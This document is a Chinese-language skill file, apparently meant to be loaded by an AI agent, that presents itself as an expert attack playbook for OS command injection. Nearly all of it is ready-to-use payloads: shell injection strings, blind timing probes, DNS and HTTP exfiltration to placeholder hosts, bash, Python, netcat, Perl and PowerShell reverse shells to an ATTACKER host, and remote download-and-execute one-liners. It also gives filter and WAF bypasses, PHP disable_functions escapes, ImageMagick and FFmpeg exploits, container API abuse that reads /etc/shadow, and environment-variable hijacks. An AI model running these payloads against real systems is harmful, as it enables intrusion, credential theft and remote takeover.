---
name: cmdi-command-injection
description: >-
  命令注入——用户输入可达 shell 命令时用。
category: web
layer: technique
tags: [technique, web, cmdi, command, injection]
---

# 技能：OS 命令注入 —— 专家攻击剧本

> **AI 加载指令**：专家级命令注入：所有 shell 元字符、盲注计时、OOB 外传、polyglot payload 及真实代码模式。基础模型易遗漏隐蔽输入向量。

## 0. 相关路由

[upload insecure files](../upload-insecure-files/SKILL.md)：当 shell 汇聚点属于更广泛的上传、导入或转换工作流时。

首选 payload 家族：

| 上下文 | 首选 | 备选 |
|---|---|---|
| 通用 shell 分隔符 | `;id` | `&&id` |
| 带引号的参数 | `";id;"` | `';id;'` |
| 盲注计时 | `;sleep 5` | `& timeout /T 5 /NOBREAK` |
| 命令替换 | `$(id)` | `` `id` `` |
| 带外 DNS | `;nslookup token.collab` | Windows `nslookup` 变体 |

```text
cat$IFS/etc/passwd
{cat,/etc/passwd}
%0aid
```

## 1. shell 元字符（注入运算符）

| 元字符 | 行为 | 示例 |
|---|---|---|
| `;` | 无条件 | `dir; whoami` |
| `\|` | 管道 | `dir \| whoami` |
| `\|\|` | 失败才执行 | `dir \|\| whoami` |
| `&` | 后台/Win 顺序 | `dir & whoami` |
| `&&` | 成功才执行 | `dir && whoami` |
| `$(cmd)` / `` `cmd` `` | 命令替换 | `echo $(whoami)` / `` echo `whoami` `` |
| `>` / `>>` | 重定向 / 追加 | `cmd > /tmp/out` / `cmd >> /tmp/out` |
| `<` | 文件作 stdin | `cmd < /etc/passwd` |
| `%0a` / `%0d%0a` | 换行 / CRLF | `cmd%0awhoami` / 多命令注入 |

## 2. 注入 payload 串

`dir=../ ; cat /etc/passwd`、`dir=../ $(cat /etc/passwd)`、`127.0.0.1 && cat /etc/passwd`、`x.com; id`、`| cat /etc/passwd`、`foo.txt & whoami > C:\inetpub\wwwroot\out.txt`。汇聚于 PHP `shell_exec`/`exec`/`system`/`passthru`、Python `os.system`/`subprocess.call(shell=True)`/`os.popen`、Node `exec`、Perl `system`、ASP `oShell.Run`。

## 3. 盲命令注入 —— 检测

响应无回显时对比有无 payload 的响应时间，延迟 5 秒以上即确认。

基于时间（Linux）：
```bash
; sleep 5
| sleep 5
$(sleep 5)
`sleep 5`
& sleep 5 &
```
基于时间（Windows）：
```bash
& timeout /T 5 /NOBREAK
& ping -n 5 127.0.0.1
& waitfor /T 5 signal777
```

通过 DNS 的 OOB（Linux）：
```bash
; nslookup OOB_CALLBACK_HOST
; host `whoami`.OOB_CALLBACK_HOST
$(nslookup $(whoami).OOB_CALLBACK_HOST)
```
通过 DNS 的 OOB（Windows）：
```bash
& nslookup OOB_CALLBACK_HOST
& nslookup %USERNAME%.OOB_CALLBACK_HOST
```

通过 HTTP 的 OOB（Linux）：
```bash
; curl http://OOB_CALLBACK_HOST/`whoami`
; wget http://OOB_CALLBACK_HOST/$(id|base64)
```
通过 HTTP 的 OOB（Windows）：
```bash
& powershell -c "Invoke-WebRequest http://OOB_CALLBACK_HOST/$(whoami)"
```

通过带外文件的 OOB：`; id > /var/www/html/RANDOM_FILE.txt`，然后访问 `https://target.com/RANDOM_FILE.txt`。

## 4. 注入上下文变体

双引号字符串内（`command "INJECT"`）：注入 `" ; id ; "` → `command "" ; id ; ""`。
单引号字符串内（`command 'INJECT'`）：注入 `'; id;'` → `command ''; id;''`。
反引号执行内：
```bash
output=`command INJECT`
x`; id ;`
```
文件路径上下文（`cat /var/log/INJECT`）：注入 `../../../etc/passwd`（路径遍历）、`access.log; id`（命令注入）。

## 5. payload 库

信息收集：
```bash
; id
; whoami
; uname -a
; cat /etc/passwd
; cat /etc/shadow
; ls /home/
; env
; printenv
; cat /proc/1/environ
; ifconfig
; cat /etc/hosts
```
反弹 shell（Linux）：
```bash
; bash -i >& /dev/tcp/ATTACKER/4444 0>&1
; bash -c 'bash -i >& /dev/tcp/ATTACKER/4444 0>&1'
; python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("ATTACKER",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'
; nc ATTACKER 4444 -e /bin/bash
; rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ATTACKER 4444 >/tmp/f
; perl -e 'use Socket;$i="ATTACKER";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
```
反弹 shell（Windows，通过 PowerShell）：
```powershell
& powershell -NoP -NonI -W Hidden -Exec Bypass -c "IEX (New-Object Net.WebClient).DownloadString('http://ATTACKER/shell.ps1')"
& powershell -c "$client = New-Object System.Net.Sockets.TCPClient('ATTACKER',4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

## 6. 过滤绕过技术

空格替代：`cat</etc/passwd`、`{cat,/etc/passwd}`、`cat$IFS/etc/passwd`、`X=$'\x20'&&cat${X}/etc/passwd`。
斜杠替代（`/` 被过滤）：`$'\057'etc$'\057'passwd`、`cat /???/???sec???`。
变量拼接绕过关键字：`a=c;b=at;c=/etc/passwd; $a$b $c`、`c=at;ca$c /etc/passwd`。
换行注入：`cmd%0Aid%0Awhoami`、`cmd$'\n'id$'\n'whoami`。

## 7. 常见注入入口点

ping/nslookup/traceroute/whois 表单；图片缩放、PDF 生成、格式转换；邮件 From/姓名字段；搜索/排序（grep、find、sort）；日志查看（tail、grep）；"运行测试"/CI/CD 钩子；DNS 查询（rDNS、WHOIS）；备份/恢复路径；归档（zip/unzip、用户提供文件名的 tar）。

## 8. 盲注判据

- 尝试基础 payload `; sleep 5`：响应有延迟 → 确认盲注 → 通过计时提取（if/then sleep）或用 OOB（Collaborator 发起 curl/nslookup）。
- 未观察到延迟 → 依次尝试 `| sleep 5`、`$(sleep 5)`、`` ` sleep 5 ` ``、URL 编码 `%3B%20sleep%205`、双重编码 `%253B%2520sleep%25205`。
- 全部被拦截 → 检查 WEB 应用层：输入过滤 → 换编码；特定命令过滤 → 空白字符绕过、`$IFS`、glob。

## 9. 高级 WAF 绕过技术

通配符展开：
```bash
/???/??t /???/p??s??
/???/???/????2 *.php
cat /e?c/p?sswd
cat /e*c/p*d
```
cat 替代方案（"cat" 被过滤）：
```bash
tac /etc/passwd
nl /etc/passwd
head /etc/passwd
tail /etc/passwd
more /etc/passwd
less /etc/passwd
sort /etc/passwd
uniq /etc/passwd
rev /etc/passwd | rev
xxd /etc/passwd
strings /etc/passwd
od -c /etc/passwd
base64 /etc/passwd
```
PHP 注释插入：`sys/*x*/tem('id')`（eval 上下文中忽略 `/* */`）。XOR 构造字符串：
```php
$_=('%01'^'`').('%13'^'`').('%13'^'`').('%05'^'`').('%12'^'`').('%14'^'`');
$_('%13%19%13%14%05%0d'|'%60%60%60%60%60%60');
```
生成 `assert`，求值 `assert("system")`。Base64/ROT13：
```php
base64_decode('c3lzdGVt')('id');
str_rot13('flfgrz')('id');
```
chr() 拼接：`chr(115).chr(121).chr(115).chr(116).chr(101).chr(109)` → `"system"`。美元符号变量技巧：`cat$IFS/etc/passwd`、`cat${IFS}/etc/passwd`、`c${x}at /etc/passwd`（`$x` 未设置 → 展开为空 → `"cat"`）。

## 10. PHP disable_functions 绕过路径

`system()`、`exec()`、`shell_exec()`、`passthru()`、`popen()`、`proc_open()` 全被禁用时：

路径 1：LD_PRELOAD + mail()/putenv() —— `putenv("LD_PRELOAD=/tmp/evil.so"); mail("a@b.com", "", "");`（见 §14）。

路径 2：Shellshock (CVE-2014-6271)
```php
putenv("PHP_LOL=() { :; }; /usr/bin/id > /tmp/out");
mail("a@b.com", "", "");
```
路径 3：Apache mod_cgi + .htaccess
```php
file_put_contents('/var/www/html/.htaccess', 'Options +ExecCGI\nAddHandler cgi-script .sh');
file_put_contents('/var/www/html/cmd.sh', "#!/bin/bash\necho Content-type: text/html\necho\n$1");
chmod('/var/www/html/cmd.sh', 0755);
```
访问 `/cmd.sh?id`。

路径 4：PHP-FPM / FastCGI —— socket（`/var/run/php-fpm.sock` 或 9000 端口）可访问时发送构造的 FastCGI 请求，用不同 php.ini 执行任意 PHP；工具 `https://github.com/neex/phuip-fpizdam`；覆盖 `PHP_VALUE=auto_prepend_file=/tmp/shell.php`。

路径 5：COM 对象（Windows，启用 COM 扩展）
```php
$wsh = new COM('WScript.Shell');
$exec = $wsh->Run('cmd /c whoami > C:\inetpub\wwwroot\out.txt', 0, true);
```

路径 6：ImageMagick Delegate (CVE-2016-3714 "ImageTragick") —— 上传内嵌命令的 SVG/MVG，见 §11。其他：通过 `php://filter/convert.iconv` 利用 iconv (CVE-2024-2961)；扩展启用时 FFI（`FFI::cdef` + `libc`）。

## 11. 组件级命令注入

ImageMagick Delegate 滥用（MVG；或 `convert '|id' out.png`）：
```text
push graphic-context
viewbox 0 0 640 480
image over 0,0 0,0 'https://127.0.0.1/x.php?x=`id > /tmp/out`'
pop graphic-context
```
另一 MVG 形式：`fill 'url(https://example.com/image.jpg"|id > /tmp/pwned")'`。

FFmpeg（HLS/concat 协议，上传为 .m3u8）：
```text
#EXTM3U
#EXT-X-MEDIA-SEQUENCE:0
#EXTINF:10.0,
concat:http://attacker.com/header.txt|file:///etc/passwd
#EXT-X-ENDLIST
```
Elasticsearch Groovy 脚本（5.x 之前）：
```json
POST /_search
{
  "query": { "match_all": {} },
  "script_fields": {
    "cmd": {
      "script": "Runtime rt = Runtime.getRuntime(); rt.exec('id')"
    }
  }
}
```
Ping/Traceroute/NSLookup 诊断页面：`127.0.0.1; id`、`127.0.0.1 && cat /etc/passwd`、`` `id`.attacker.com ``（反引号 DNS 外传）。其他汇聚点：PDF 生成器（wkhtmltopdf / WeasyPrint）、Git 封装器（`git clone` URL / 钩子）。

## 12. cmd.exe / PowerShell 注入矩阵

| 特性 | cmd.exe | PowerShell |
|---|---|---|
| **命令分隔符** | `&`, `&&`, `\|\|`, `;`（有限） | `;`, `\|`, `&`（调用运算符） |
| **变量展开** | `%VARIABLE%`, `!VAR!`（延迟） | `$env:VARIABLE`, `$Variable` |
| **转义字符** | `^`（脱字符） | `` ` ``（反引号） |
| **命令替换** | `FOR /F` 循环 | `$()` 子表达式 |
| **编码执行** | 不适用 | `-EncodedCommand`（base64 UTF-16LE） |
| **管道** | `\|`（仅 stdout） | `\|`（对象，而非文本） |
| **注释** | `REM`, `::` | `#` |
| **字符串引号** | 仅 `"double"` | `"double"`, `'single'`（不展开） |

cmd.exe 专用 payload：
```batch
dir & whoami
dir && whoami
dir || whoami
w^h^o^a^m^i
n^e^t u^s^e^r
set CMD=whoami
%CMD%
nslookup %USERNAME%.attacker.com
nslookup %COMPUTERNAME%.attacker.com
cmd /V:ON /C "set x=whoami&!x!"
```
PowerShell 专用 payload：
```powershell
Get-Process; whoami
"$(whoami)"
Write-Output $(hostname)
powershell -EncodedCommand dwBoAG8AYQBtAGkA
$a='who';$b='ami';iex "$a$b"
& (gcm *ke-*) "whoami"
IEX (New-Object Net.WebClient).DownloadString('http://attacker/payload.ps1')
IEX (iwr http://attacker/payload.ps1 -UseBasicParsing).Content
powershell -Version 2 -Command "whoami"
```
跨平台差异：

| 目标 | 时间延迟 | DNS 外传 | 文件读取 |
|---|---|---|---|
| Linux/macOS | `sleep 5` | `nslookup $(whoami).atk.com` | `cat /etc/passwd` |
| cmd.exe | `timeout /T 5 /NOBREAK` | `nslookup %USERNAME%.atk.com` | `type C:\Windows\win.ini` |
| PowerShell | `Start-Sleep 5` | `nslookup $(whoami).atk.com` | `Get-Content C:\Windows\win.ini` |

检测优先的多语言 payload（sh/bash/cmd 通用，其中一个分隔符生效）：
```text
;sleep${IFS}5;#&timeout /T 5 /NOBREAK&#
```

## 13. 容器 / K8s exec 注入

kubectl exec 注入：
```text
kubectl exec $POD_NAME -- /bin/sh -c "echo $USER_INPUT"
POD_NAME="mypod -- /bin/sh -c whoami #"
→ kubectl exec mypod -- /bin/sh -c whoami # -- /bin/sh -c "echo ..."
USER_INPUT='"; cat /etc/passwd; echo "'
→ kubectl exec pod -- /bin/sh -c "echo ""; cat /etc/passwd; echo """
```
Docker exec 注入：
```text
docker exec $CONTAINER_NAME $COMMAND
CONTAINER_NAME="web_app -u root web_app"
→ docker exec web_app -u root web_app $COMMAND
COMMAND="status; cat /etc/shadow"
→ docker exec container /bin/sh -c "status; cat /etc/shadow"
```
容器运行时 API（未认证）：
```text
POST /containers/create HTTP/1.1
{"Image":"alpine","Cmd":["/bin/sh","-c","cat /host/etc/shadow"],"Binds":["/:/host"]}
POST /containers/{id}/start
POST /containers/{id}/exec {"Cmd":["cat","/host/etc/shadow"]}
POST /api/v1/namespaces/default/pods/{name}/exec?command=whoami&stdout=true
```
Docker socket（2375/2376 或 `/var/run/docker.sock`）；Kubernetes API（6443/8443 未认证）。汇聚点：CI/CD 构建参数/环境变量；K8s CronJob `.spec.containers[].command`；Helm values 经 `{{ }}` 进 pod spec；编排 UI（Portainer、Rancher）"运行命令"。

## 14. 环境变量注入

若干变量具有**隐式执行**语义。Linux / Unix：

| 变量 | 效果 | 利用 |
|---|---|---|
| `LD_PRELOAD` | 在任何共享库之前加载；进程启动时运行构造函数 | `putenv("LD_PRELOAD=/tmp/evil.so"); mail("a@b","","");` |
| `LD_LIBRARY_PATH` | 覆盖库搜索路径 | 将恶意 `libc.so.6` 放入受控目录 |
| `BASH_ENV` | 非交互式 bash 启动时执行 | `BASH_ENV=/tmp/evil.sh` → 任何 `system()` / `popen()` 调用都会加载它 |
| `ENV` | 对 POSIX `sh` 与 BASH_ENV 相同 | `ENV=/tmp/evil.sh` |
| `BASH_FUNC_<name>%%` | 导出的 bash 函数定义；`bash -c` 在 PATH 之前解析函数 | `env 'BASH_FUNC_id%%=() { id; }' bash -c id` —— 函数会遮蔽真正的二进制文件 |
| `PROMPT_COMMAND` | 每次交互式提示符前执行 | `PROMPT_COMMAND="curl http://atk.com/$(whoami)"` |
| `PS1` | 提示符字符串，在 bash 中支持 `$()` 展开 | `PS1='$(cat /etc/passwd > /tmp/out) \$ '` |
| `PYTHONSTARTUP` | 解释器启动时执行的 Python 脚本 | 注入恶意 `.py` 文件的路径 |
| `PERL5OPT` | 传给每次 Perl 调用的选项 | `PERL5OPT='-Mbase;system("id")'` |
| `NODE_OPTIONS` | 传给每次 Node.js 调用的选项 | `NODE_OPTIONS='--require /tmp/evil.js'` |
| `RUBYOPT` | Ruby 的选项 | `RUBYOPT='-r/tmp/evil.rb'` |

Windows：

| 变量 | 效果 |
|---|---|
| `COMSPEC` | 命令解释器路径；`system()` 调用使用它 → 设置为恶意可执行文件 |
| `PATH` | 命令解析顺序；恶意二进制放路径靠前 → DLL/EXE 搜索顺序劫持 |
| `PSModulePath` | PowerShell 从这些路径自动加载模块 → 植入恶意模块 |

PHP `putenv()` + `mail()`：`putenv("LD_PRELOAD=/tmp/evil.so"); mail("a@b.com","","","");`。
Git 钩子：`GIT_DIR=/tmp/evil_repo/.git git status`。Node.js：`NODE_OPTIONS="--require=/tmp/reverse_shell.js" node /app/server.js`。
